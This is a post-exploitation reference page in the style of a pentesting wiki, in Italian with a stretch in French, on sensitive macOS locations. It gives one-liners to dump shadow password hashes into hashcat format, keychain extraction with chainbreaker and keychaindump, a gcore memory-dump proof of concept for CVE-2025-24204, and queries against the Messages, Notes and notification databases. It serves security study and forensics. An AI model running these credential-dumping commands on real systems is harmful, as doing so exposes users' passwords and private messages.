# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Posizioni sensibili e daemon interessanti di macOS

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Password

### <span class="translation-source-anchor" id="shadow-passwords"></span>Password shadow

La password shadow è archiviata insieme alla configurazione dell'utente in plist che si trovano in **`/var/db/dslocal/nodes/Default/users/`**.\
La seguente one-liner può essere usata per scaricare **tutte le informazioni sugli utenti** (incluse quelle relative agli hash):

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Script come questo**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) o [**questo**](https://github.com/octomagon/davegrohl.git) possono essere usati per convertire l'hash nel **formato** di **hashcat**.

Una one-liner alternativa che scarica le credenziali di tutti gli account non di servizio nel formato hashcat `-m 7100` (macOS PBKDF2-SHA512):

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Un altro modo per ottenere `ShadowHashData` di un utente consiste nell'usare `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Convertire ShadowHashData copiato su Linux

Se l'attributo è stato copiato su un host Linux per il cracking, salva **solo i suoi byte esadecimali** (non l'etichetta `ShadowHashData:`) in `shadowhash.hex`. Su Ubuntu, `libplist-utils` converte il plist binario decodificato in XML leggibile, senza usare `plutil` di macOS.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

Nel file XML, usa `iterations` e i valori base64 di `salt` ed `entropy` da **`SALTED-SHA512-PBKDF2`**, non il verificatore SRP separato. Imposta `salt_b64` e `entropy_b64` sui rispettivi contenuti XML `<data>`. Decodificali in esadecimale e componi una riga nel formato `$ml$<iterations>$<salt_hex>$<entropy_hex>` per la modalità Hashcat `7100`. Si tratta di un tentativo di indovinare la password offline dopo aver acquisito l'hash con privilegi elevati, non di un metodo per ottenere l'accesso iniziale o l'escalation dei privilegi.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Questo file viene **usato solo** quando l'ID di sistema è in esecuzione in **modalità utente singolo** (quindi non molto spesso).

### <span class="translation-source-anchor" id="keychain-dump"></span>Dump del portachiavi

Tieni presente che, quando si usa il binario security per **scaricare le password decrittate**, vengono visualizzate diverse richieste che chiedono all'utente di autorizzare l'operazione.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

Nelle versioni moderne di macOS, gli archivi principali più interessanti sono in genere **`~/Library/Keychains/login.keychain-db`** e **`/Library/Keychains/System.keychain`**. Sono file basati su SQLite, ma l'accesso in chiaro è comunque gestito da **`securityd`**: sottrarre il database grezzo fornisce principalmente metadati e blob crittografati, a meno che non si recuperino anche la password dell'utente, `SystemKey` o una chiave master presente in memoria.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> In base a questo commento [juuso/keychaindump#10 (commento)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760), sembra che questi strumenti non funzionino più su Big Sur.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Panoramica di Keychaindump

È stato sviluppato uno strumento chiamato **keychaindump** per estrarre password dai portachiavi di macOS, ma presenta dei limiti nelle versioni più recenti di macOS, come Big Sur, come indicato in una [discussione](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). Per usare **keychaindump** , l'attaccante deve ottenere l'accesso ed elevare i privilegi a **root**. Lo strumento sfrutta il fatto che, per comodità, il portachiavi viene sbloccato per impostazione predefinita al login dell’utente, consentendo alle applicazioni di accedervi senza richiedere ripetutamente la password dell’utente. Tuttavia, se un utente sceglie di bloccare il proprio portachiavi dopo ogni utilizzo, **keychaindump** diventa inefficace.

**Keychaindump** opera prendendo di mira un processo specifico chiamato **securityd**, descritto da Apple come un daemon per le operazioni di autorizzazione e crittografia, essenziale per accedere al portachiavi. Il processo di estrazione prevede l’individuazione di una **chiave master** derivata dalla password di accesso dell’utente. Questa chiave è essenziale per leggere il file del portachiavi. Per individuare la **chiave master**, **keychaindump** esegue la scansione dell’heap di memoria di **securityd** usando il comando `vmmap`, cercando potenziali chiavi nelle aree contrassegnate come `MALLOC_TINY`. Per esaminare queste posizioni di memoria si usa il comando seguente:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Dopo aver individuato le potenziali chiavi master, **keychaindump** cerca negli heap uno schema specifico (`0x0000000000000018`) che indica una possibile chiave master. Per utilizzare questa chiave sono necessari ulteriori passaggi, tra cui la deoffuscazione, come descritto nel codice sorgente di **keychaindump**. Gli analisti che si concentrano su quest’area dovrebbero tenere presente che i dati cruciali per decrittografare il portachiavi sono memorizzati nella memoria del processo **securityd** . Un esempio di comando per eseguire **keychaindump** è:

```bash
sudo ./keychaindump
```

### chainbreaker

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) può estrarre in modo forensicamente valido i seguenti tipi di informazioni da un portachiavi macOS:

- Password del portachiavi sottoposta ad hashing, adatta a essere sottoposta a cracking con [hashcat](https://hashcat.net/hashcat/) o [John the Ripper](https://www.openwall.com/john/)
- Password Internet
- Password generiche
- Chiavi private
- Chiavi pubbliche
- Certificati X509
- Note sicure
- Password Appleshare

Se si dispone della password di sblocco del portachiavi, di una chiave master ottenuta con [volafox](https://github.com/n0fate/volafox) o [volatility](https://github.com/volatilityfoundation/volatility), oppure di un file di sblocco come SystemKey, Chainbreaker fornirà anche le password in chiaro.

Senza uno di questi metodi per sbloccare il portachiavi, Chainbreaker mostrerà tutte le altre informazioni disponibili.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Estrarre le chiavi del portachiavi**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Estrarre le chiavi del portachiavi (con password) con SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Estrarre le chiavi del portachiavi (con password) sottoponendo l’hash a cracking**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Esportare le chiavi del portachiavi (con le password) con un dump della memoria**

[Segui questi passaggi](../index.html#dumping-memory-with-osxpmem) per eseguire un **dump della memoria**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Esportare le chiavi del portachiavi (con le password) usando la password dell’utente**

Se conosci la password dell’utente, puoi usarla per **esportare e decrittare i portachiavi dell’utente**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Chiave master del portachiavi tramite entitlement `gcore` (CVE-2025-24204)

macOS 15.0 (Sequoia) includeva `/usr/bin/gcore` con l’entitlement **`com.apple.system-task-ports.read`** , consentendo a qualsiasi amministratore locale (o app firmata malevola) di eseguire il dump della **memoria di qualsiasi processo, anche con SIP/TCC applicati**. Il dump di `securityd` rivela in chiaro la **chiave master del portachiavi** e permette di decrittare `login.keychain-db` senza la password dell’utente.<sup>[[1]](#references)</sup>

**Riproduzione rapida nelle versioni vulnerabili (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Fornisci la chiave esadecimale estratta a Chainbreaker (`--key <hex>`) per decrittare il portachiavi di login. Apple ha rimosso l’entitlement in **macOS 15.3+**, quindi funziona solo nelle versioni di Sequoia non aggiornate o nei sistemi che hanno mantenuto il binario vulnerabile.

### kcpassword

Il file **kcpassword** contiene la **password di login dell’utente**, ma solo se il proprietario del sistema ha **abilitato il login automatico**. Di conseguenza, l’utente accederà automaticamente senza che gli venga chiesta la password (cosa non molto sicura).

La password è memorizzata nel file **`/etc/kcpassword`** sottoposta a XOR con la chiave **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Se la password dell’utente è più lunga della chiave, la chiave verrà riutilizzata.\
In questo modo è piuttosto facile recuperare la password, ad esempio con script come [**questo**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Informazioni interessanti nei database

### <span class="translation-source-anchor" id="messages"></span>Messaggi

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Notifiche

Prima di **Sequoia**, di solito è possibile trovare l’archivio di Centro notifiche in **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. Con **Sequoia+** , Apple lo ha spostato nel contenitore di gruppo protetto da TCC **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

La maggior parte delle informazioni interessanti è memorizzata nelle colonne **blob** , quindi dovrai estrarre quei contenuti e convertirli in un formato leggibile (`plutil -p -`, `strings` o un piccolo parser). Esempi di analisi rapida:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Problemi recenti di privacy (database di NotificationCenter)

- In macOS **14.7–15.1** , Apple memorizzava il contenuto dei banner nel database SQLite `db2/db` senza un’adeguata rimozione dei dati sensibili. Le CVE **CVE-2024-44292/44293/40838/54504** consentivano a qualsiasi utente locale di leggere il testo delle notifiche degli altri utenti semplicemente aprendo il database (senza richiesta TCC).<sup>[[3]](#references)</sup>
- Apple ha mitigato il problema spostando il database in `group.com.apple.usernoted` e proteggendolo con TCC nelle versioni più recenti di Sequoia; pertanto, sui sistemi attuali, normalmente serve il contesto utente corretto o un bypass di TCC per leggerlo.<sup>[[4]](#references)</sup>
- Nei sistemi legacy, copia insieme i file `db`, `db-wal` e `db-shm` prima di aggiornare o riavviare, se vuoi conservare i reperti.

### <span class="translation-source-anchor" id="notes"></span>Note

Les **notes** utilisateur se trouvent dans `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Si la commande ci-dessus est trop verbeuse, exportez `ZICNOTEDATA.ZDATA`, décompressez-le avec gunzip et analysez le protobuf : c’est généralement plus fiable que d’exécuter directement `strings` sur la base SQLite.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Tâches d’arrière-plan / éléments d’ouverture de session

Depuis **Ventura**, les éléments d’ouverture de session approuvés par l’utilisateur et plusieurs tâches d’arrière-plan sont suivis dans des stockages **BTM** , tels que **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** et le cache système versionné **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Ces fichiers sont utiles pour identifier rapidement les mécanismes de persistance, les outils auxiliaires et certains éléments d’arrière-plan gérés par MDM :

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Pour en savoir plus sur la persistance et les mécanismes internes de BTM, consultez [la page sur les emplacements de démarrage automatique](../../macos-auto-start-locations.md#login-items) et [les notes sur la gestion des tâches d’arrière-plan](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Préférences

Dans macOS, les préférences des applications se trouvent dans **`$HOME/Library/Preferences`** ; dans iOS, elles se trouvent dans `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

Dans macOS, l’outil en ligne de commande **`defaults`** permet de **modifier le fichier de préférences**.

**`/usr/sbin/cfprefsd`** possède les services XPC `com.apple.cfprefsd.daemon` et `com.apple.cfprefsd.agent` et peut être appelé pour effectuer des opérations telles que la modification des préférences.

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>Fichier permissions.plist d’OpenDirectory

Le fichier `/System/Library/OpenDirectory/permissions.plist` contient les autorisations appliquées aux attributs des nœuds et est protégé par SIP.\
Ce fichier accorde des autorisations à des utilisateurs spécifiques par UUID (et non par uid), afin qu’ils puissent accéder à certaines informations sensibles comme `ShadowHashData`, `HeimdalSRPKey` et `KerberosKeys`, entre autres :

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Notifications système

### <span class="translation-source-anchor" id="darwin-notifications"></span>Notifications Darwin

Le démon principal des notifications est **`/usr/sbin/notifyd`**. Pour recevoir des notifications, les clients doivent s’enregistrer via le port Mach `com.apple.system.notification_center` (vérifiez-les avec `sudo lsmp -p <pid notifyd>`). Le démon peut être configuré à l’aide du fichier `/etc/notify.conf`.

Les noms utilisés pour les notifications sont des notations DNS inversées uniques. Lorsqu’une notification est envoyée à l’un de ces noms, le ou les clients ayant indiqué qu’ils peuvent la traiter la reçoivent.

Il est possible de vider l’état actuel (et de voir tous les noms) en envoyant le signal SIGUSR2 au processus notifyd, puis en lisant le fichier généré : `/var/run/notifyd_<pid>.status` :

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Centre de notifications distribuées

Le **Centre de notifications distribuées** , dont le principal binaire est **`/usr/sbin/distnoted`**, constitue une autre façon d’envoyer des notifications. Il expose certains services XPC et effectue des vérifications pour tenter de vérifier les clients.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Notifications push Apple (APN)

Dans ce cas, les applications peuvent s’enregistrer pour des **rubriques**. Le client génère un jeton en contactant les serveurs d’Apple via **`apsd`**.\
Quindi anche i provider avranno generato un token e potranno connettersi ai server di Apple per inviare messaggi ai client. Questi messaggi verranno ricevuti localmente da **`apsd`** , che inoltrerà la notifica all'applicazione in attesa.

Le preferenze si trovano in `/Library/Preferences/com.apple.apsd.plist`.

In macOS è presente un database locale dei messaggi in `/Library/Application\ Support/ApplePushService/aps.db`, mentre in iOS si trova in `/var/mobile/Library/ApplePushService`. Contiene 3 tabelle: `incoming_messages`, `outgoing_messages` e `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

È inoltre possibile ottenere informazioni sul demone e sulle connessioni usando:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Notifiche utente

Si tratta di notifiche che l'utente dovrebbe visualizzare sullo schermo:

- **`CFUserNotification`**: queste API consentono di mostrare sullo schermo un pop-up con un messaggio.
- **Il Bulletin Board**: in iOS mostra un banner che scompare e viene archiviato nel Centro notifiche.
- **`NSUserNotificationCenter`**: il servizio legacy del Centro notifiche su macOS. Nelle versioni precedenti, il database si trova in genere in `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; da Sequoia in poi è stato spostato in `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [HelpNetSecurity – autorizzazione gcore di macOS consentiva l'estrazione della chiave master del Portachiavi (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Sicurezza delle piattaforme Apple – protezione dei dati del Portachiavi](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – divulgazione del database SQLite del Centro notifiche (CVE-2024-44292 e altri)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple affronta le preoccupazioni sulla privacy relative al database del Centro notifiche in macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – cracking delle password di macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Hash di esempio di Hashcat – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
